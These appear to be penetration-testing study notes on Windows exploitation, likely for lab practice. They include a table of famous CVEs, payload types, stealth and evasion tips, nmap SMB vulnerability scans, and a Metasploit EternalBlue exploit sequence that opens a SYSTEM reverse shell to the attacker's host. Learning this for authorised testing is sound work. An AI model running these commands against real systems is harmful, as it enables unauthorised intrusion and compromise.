# Infiltrating Windows — Reference Notes

## 1. Famous Windows Exploits (Quick Reference)
| Exploit / CVE | Service / Area | What It Does |
| :--- | :--- | :--- |
| **EternalBlue (`MS17-010`)** | SMB (`445`) | Remote Code Execution (WannaCry & NotPetya) |
| **MS08-067** | SMB (`445`) | Older SMB flaw (Conficker & Stuxnet) |
| **PrintNightmare** | Print Spooler | RCE leading to `SYSTEM` privileges |
| **BlueKeep (`CVE-2019-0708`)** | RDP (`3389`) | RCE on older Windows versions |
| **Zerologon (`CVE-2020-1472`)** | Active Directory | Netlogon cryptographic flaw for domain compromise |
| **Sigred (`CVE-2020-1350`)** | DNS | Windows DNS Server flaw (Domain Admin potential) |
| **SeriousSam (`CVE-2021-36934`)** | SAM Database | Misconfigured permissions allowing credential dumping |

> **Easy Tip:** `EternalBlue = SMB` | `BlueKeep = RDP`

## 2. Windows Payload File Types & Tools
* **`.bat` (Batch):** Simple automated DOS commands.
* **`.ps1` (PowerShell):** Modern, powerful Windows scripting (`.NET`).
* **`.dll` (Dynamic Link Library):** Used for DLL hijacking/injection to elevate privileges.
* **`.msi` (Windows Installer):** Executed via `msiexec` for payloads / reverse shells.
* **`.vbs` (VBScript):** Older scripting often used in phishing documents/macros.
* **Payload Tools:** `MSFVenom`, `Metasploit`, `Payloads All The Things`, `Nishang`, `Mythic C2`.
* **File Transfer Tools:** `Impacket`, SMB shares (`ADMIN$`, `C$`), HTTP/S, FTP/TFTP.

## 3. CMD vs PowerShell
* Prompt **`C:\Windows\system32>`** → **CMD**
* Prompt **`PS C:\Windows\system32>`** → **PowerShell**

| Feature | CMD (`cmd.exe`) | PowerShell |
| :--- | :--- | :--- |
| **Input / Output** | Plain text | `.NET` objects |
| **History / Stealth** | Does not save session history (stealthier) | Saves command history |
| **Execution Policy** | No script restrictions | May block scripts |
| **Older Windows (XP)** | Always available | Windows 7 and newer |
| **Best For** | Simple commands, `.bat` files, `net` commands | Custom scripts, `.NET`, cloud tasks |

## 4. Bonus: WSL & PowerShell Core
* **WSL (Windows Subsystem for Linux):** Runs Linux inside Windows; Windows Defender and Firewall may not inspect all WSL network traffic.
* **PowerShell Core:** PowerShell running on Linux for cross-platform scripting.

---

## 5. Commands — Windows Fingerprinting & SMB Vuln Checks
```bash
# Check TTL (128 = Windows, 64 = Linux)
ping -c 2 <TARGET_IP>

# OS Detection & Aggressive Scan
sudo nmap -v -O <TARGET_IP>
sudo nmap -v -A -Pn <TARGET_IP>

# Banner Grabbing on open ports
sudo nmap -v <TARGET_IP> --script banner.nse

# Check EternalBlue (MS17-010) & SMB vulns
sudo nmap -p 445 --script smb-vuln-ms17-010 <TARGET_IP>
sudo nmap -p 445 --script smb-vuln* <TARGET_IP>
```

## 6. Commands — Metasploit MS17-010 (EternalBlue)
```bash
# Launch Metasploit
msfconsole

# 1. Safe Vulnerability Check
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS <TARGET_IP>
run

# 2. Exploit (Get SYSTEM Shell)
search eternal
use exploit/windows/smb/ms17_010_psexec
set RHOSTS <TARGET_IP>
set LHOST <YOUR_VPN_IP>
set LPORT 4444
exploit

# 3. Meterpreter Basics
getuid    # Check privilege (e.g., NT AUTHORITY\SYSTEM)
shell     # Drop into CMD / PowerShell
```
